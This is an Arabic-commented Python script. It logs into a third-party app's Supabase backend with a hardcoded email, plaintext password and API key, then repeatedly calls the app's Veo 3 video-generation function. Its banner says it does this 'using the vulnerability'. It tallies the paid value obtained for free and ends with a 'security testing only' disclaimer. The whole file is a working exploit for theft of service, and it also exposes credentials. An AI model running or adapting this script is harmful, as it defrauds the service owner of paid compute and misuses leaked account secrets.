#!/usr/bin/env python3
"""
مولد فيديو Veo 3 مجاني - نسخة تلقائية
"""

import json
import subprocess
import time
import sys

SUPABASE_URL = "https://uprondbfnraoqttzrwps.supabase.co"
ANON_KEY = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InVwcm9uZGJmbnJhb3F0dHpyd3BzIiwicm9sZSI6ImFub24iLCJpYXQiOjE3Njk3Mjc0MTYsImV4cCI6MjA4NTMwMzQxNn0.QP5zytyzpaYMJJzF7Yy-EmNRREDNdqLl_QrDW7EsNQQ"

def get_jwt():
    """الحصول على JWT"""
    print("🔑 جاري تسجيل الدخول...")
    
    cmd = [
        "curl", "-s", "-X", "POST",
        f"{SUPABASE_URL}/auth/v1/token?grant_type=password",
        "-H", f"apikey: {ANON_KEY}",
        "-H", "Content-Type: application/json",
        "-d", '{"email":"simoali2002@gmail.com","password":"Youssfeali@@"}'
    ]
    
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=10)
        data = json.loads(result.stdout)
        
        if "access_token" in data:
            jwt = data["access_token"]
            print("✅ تم تسجيل الدخول بنجاح")
            
            # فك تشفير JWT لعرض session_id
            try:
                parts = jwt.split('.')
                if len(parts) >= 2:
                    import base64
                    payload = parts[1]
                    padding = 4 - len(payload) % 4
                    if padding != 4:
                        payload += "=" * padding
                    
                    decoded = base64.b64decode(payload).decode('utf-8')
                    payload_data = json.loads(decoded)
                    
                    print(f"   session_id: {payload_data.get('session_id', 'غير موجود')}")
                    print(f"   user_id: {payload_data.get('sub', 'غير معروف')}")
            except:
                pass
            
            return jwt
        else:
            print(f"❌ فشل تسجيل الدخول: {data}")
            return None
            
    except Exception as e:
        print(f"❌ خطأ في تسجيل الدخول: {e}")
        return None

def create_veo3_video(jwt, prompt):
    """إنشاء فيديو Veo 3"""
    print(f"\n🎬 جاري إنشاء فيديو: {prompt}")
    
    payload = {
        "action": "create",
        "prompt": prompt,
        "aspect_ratio": "16:9",
        "duration": 10
    }
    
    cmd = [
        "curl", "-s", "-X", "POST",
        f"{SUPABASE_URL}/functions/v1/generate-veo3",
        "-H", f"Authorization: Bearer {jwt}",
        "-H", "Content-Type: application/json",
        "-d", json.dumps(payload)
    ]
    
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
        data = json.loads(result.stdout)
        
        if data.get("success"):
            task_id = data.get("taskId")
            print(f"✅ تم إنشاء الفيديو مجانًا!")
            print(f"   Task ID: {task_id}")
            print(f"   الحالة: {data.get('status', 'processing')}")
            return task_id
        else:
            print(f"❌ فشل: {data}")
            return None
            
    except Exception as e:
        print(f"❌ خطأ: {e}")
        return None

def check_video_status(jwt, task_id):
    """التحقق من حالة الفيديو"""
    print(f"\n🔍 جاري التحقق من حالة المهمة: {task_id}")
    
    payload = {
        "action": "status",
        "taskId": task_id
    }
    
    cmd = [
        "curl", "-s", "-X", "POST",
        f"{SUPABASE_URL}/functions/v1/generate-veo3",
        "-H", f"Authorization: Bearer {jwt}",
        "-H", "Content-Type: application/json",
        "-d", json.dumps(payload)
    ]
    
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=10)
        data = json.loads(result.stdout)
        
        print(f"   الحالة: {data}")
        return data
        
    except Exception as e:
        print(f"❌ خطأ: {e}")
        return None

def main():
    """الواجهة الرئيسية"""
    print("="*80)
    print("🎬 مولد فيديو Veo 3 AI مجاني (باستخدام الثغرة)")
    print("="*80)
    
    # 1. تسجيل الدخول
    jwt = get_jwt()
    if not jwt:
        print("❌ لا يمكن المتابعة بدون تسجيل الدخول")
        return
    
    # 2. إنشاء فيديو تلقائي
    prompts = [
        "قطة تلعب بكرة في الحديقة",
        "منظر طبيعي جبلي مع شلال",
        "مدينة المستقبل مع سيارات طائرة",
        "شاطئ بحري في غروب الشمس",
        "غابة سحرية مع كائنات خيالية"
    ]
    
    tasks = []
    
    for i, prompt in enumerate(prompts, 1):
        print(f"\n{'='*80}")
        print(f"🎬 الفيديو {i}/{len(prompts)}")
        print(f"{'='*80}")
        
        task_id = create_veo3_video(jwt, prompt)
        
        if task_id:
            tasks.append({
                "number": i,
                "task_id": task_id,
                "prompt": prompt,
                "time": time.time()
            })
        
        # انتظار 3 ثواني بين كل فيديو
        if i < len(prompts):
            print(f"\n⏳ انتظر 3 ثواني للفيديو التالي...")
            time.sleep(3)
    
    # 3. عرض النتائج
    print("\n" + "="*80)
    print("📊 نتائج إنشاء الفيديوهات")
    print("="*80)
    
    if tasks:
        print(f"\n✅ تم إنشاء {len(tasks)} فيديو مجانًا بنجاح!")
        print(f"💰 القيمة التقديرية: ${len(tasks) * 0.10:.2f} - ${len(tasks) * 0.20:.2f}")
        
        print("\n📋 قائمة المهام المنشأة:")
        for task in tasks:
            print(f"\n{task['number']}. {task['prompt'][:40]}...")
            print(f"   Task ID: {task['task_id']}")
            print(f"   الوقت: {time.ctime(task['time'])}")
        
        # التحقق من حالة آخر مهمة
        if tasks:
            last_task = tasks[-1]
            print(f"\n🔍 التحقق من حالة آخر مهمة ({last_task['task_id']})...")
            check_video_status(jwt, last_task['task_id'])
    else:
        print("❌ لم يتم إنشاء أي فيديوهات")
    
    print("\n" + "="*80)
    print("⚠️  تحذير: هذه الأداة للاختبار الأمني فقط")
    print("💰 التكلفة الحقيقية: $0.05-$0.20 لكل فيديو")
    print("="*80)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n🛑 تم إيقاف الأداة بواسطة المستخدم")
    except Exception as e:
        print(f"\n❌ خطأ غير متوقع: {e}")